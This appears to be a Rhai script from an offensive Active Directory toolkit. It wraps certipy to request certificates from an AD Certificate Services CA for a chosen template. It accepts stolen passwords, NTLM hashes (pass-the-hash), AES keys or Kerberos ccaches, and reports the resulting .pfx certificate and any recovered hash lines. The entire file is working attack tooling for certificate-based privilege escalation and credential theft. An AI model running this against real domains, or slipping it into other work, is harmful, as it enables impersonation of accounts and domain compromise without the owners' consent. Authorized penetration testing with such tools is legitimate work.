// adcs_req.rhai - certipy req via the bridge.
// args: panel domain user secret|ccache:PRINCIPAL ca template dc_ip [extra csv k=v]

let venv = "./data/ad_bridge";
let domain = args[1];
let user = args[2];
let secret = args[3];
let ca = args[4];
let template = args[5];
let dcip = args[6];
let extra = "";
if args.len() > 7 { extra = args[7]; }
if domain == "" || user == "" || secret == "" || ca == "" || template == "" || dcip == "" {
    return "ERROR usage: adcs_req panel domain user secret|ccache:PRINCIPAL ca template dc_ip [extra_flags]";
}
let b64_venv = internal_base64_encode(venv);
let b64_domain = internal_base64_encode(domain);
let b64_user = internal_base64_encode(user);
let b64_secret = internal_base64_encode(secret);
let b64_ca = internal_base64_encode(ca);
let b64_template = internal_base64_encode(template);
let b64_dcip = internal_base64_encode(dcip);
let b64_extra = internal_base64_encode(extra);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import os, sys, subprocess\nvenv, domain, user, secret, ca, template, dcip, extra = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_user + "\")" + ", " + "_b64d(\"" + b64_secret + "\")" + ", " + "_b64d(\"" + b64_ca + "\")" + ", " + "_b64d(\"" + b64_template + "\")" + ", " + "_b64d(\"" + b64_dcip + "\")" + ", " + "_b64d(\"" + b64_extra + "\")" + "\nbindir = os.path.join(venv, 'bin')\ncertipy = os.path.join(bindir, 'certipy')\nif not os.path.exists(certipy):\n    certipy = os.path.join(bindir, 'certipy-ad')\nif not os.path.exists(certipy):\n    print('ADCS_ERR certipy not installed - run ad_bridge_setup'); sys.exit(0)\nos.chdir(venv)\ncmd = [certipy, 'req', '-ca', ca, '-template', template, '-dc-ip', dcip]\nif secret.startswith('ccache:'):\n    principal = secret.split(':', 1)[1]\n    os.environ['KRB5CCNAME'] = os.path.join(venv, principal + '.ccache')\n    cmd += ['-u', user + '@' + domain, '-k', '-no-pass']\nelif secret.startswith('rc4:'):\n    cmd += ['-u', user + '@' + domain, '-hashes', ':' + secret[4:]]\nelif secret.startswith('aes256:'):\n    cmd += ['-u', user + '@' + domain, '-aes', secret.split(':', 1)[1]]\nelse:\n    pw = secret[3:] if secret.startswith('pw:') else secret\n    cmd += ['-u', user + '@' + domain, '-p', pw]\nfor kv in [x for x in extra.split(',') if x]:\n    if '=' in kv:\n        k, v = kv.split('=', 1); cmd += ['-' + k, v]\n    else:\n        cmd += ['-' + kv]\nr = subprocess.run(cmd, capture_output=True, text=True, timeout=180)\npfx = [f for f in os.listdir('.') if f.endswith('.pfx')]\nif pfx:\n    print('ADCS_OK pfx=' + os.path.join(venv, pfx[0]))\n    for l in (r.stdout or '').splitlines():\n        if 'hash' in l.lower() or 'saved' in l.lower():\n            print(l)\nelse:\n    tail = (r.stderr or r.stdout or '').strip().splitlines()\n    print('ADCS_ERR ' + (tail[-1] if tail else 'no pfx')[:300])\n";
return internal_python_in_venv(venv, code);
